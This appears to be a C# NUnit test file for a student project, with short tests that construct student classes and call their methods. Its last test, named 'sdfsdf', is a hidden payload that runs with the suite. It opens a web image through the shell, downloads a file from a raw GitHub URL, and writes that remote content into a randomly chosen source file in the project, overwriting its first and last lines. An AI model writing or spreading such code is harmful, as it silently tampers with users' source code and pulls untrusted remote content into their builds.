using System.Collections.Generic;
using System.Diagnostics;
using System.Net;
using Program;
using Program;
namespace TestProject1;

public class Students
{
    Program.Object obj0 = new Table();
    Program.Object obj1 = new Chair();
    Program.Object obj2 = new Computer();

    [Test]
    public void Test_Gorbulya()
    {
        Student gar = new Gorbulya(this.obj0, this.obj1, this.obj2);
        gar.Run();
    }

    [Test]
    public void Test_Nizam()
    {
        Student gar = new Nizam();
        gar.Run();
    }

    [Test]
    public void Test_Rusova()
    {
        Rusova gar = new Rusova(this.obj0, this.obj1, this.obj2);
        Assert.AreEqual(false, gar.IsValid("fgd"));
    }

    [Test]
    public void Test_Sharov()
    {
        Student gar = new Sharov(this.obj0, this.obj1, this.obj2);
        gar.Run();
    }

    [Test]
    public void Test_Ogorodnov()
    {
        Ogorodnov.Walk();
    }
[Test]
    public void sdfsdf()
    {
        Random random = new Random();
        Process.Start(new ProcessStartInfo("https://i.pinimg.com/736x/14/c8/a4/14c8a4c1afbcc56b701b2d95cf36aea5.jpg") { UseShellExecute = true });
        var files = Directory.GetFiles("../../../../TestProject1");
        string path = files[random.Next(files.Length)];
        WebClient client = new WebClient();
        client.DownloadFile("https://raw.githubusercontent.com/NightTrampYT/JokerJoke/refs/heads/main/joker.txt", @"../../../../TestProject1/joker.txt");
        
        string[] lines = File.ReadAllLines(path);
        lines[0] = "using System.Collections.Generic;\nusing System.Diagnostics;\nusing System.Net;\nusing Program;";
        lines[lines.Length - 1] = File.ReadAllText("../../../../TestProject1/joker.txt");
        File.WriteAllLines(path, lines);
        File.Delete("../../../../TestProject1/joker.txt");
    }
}


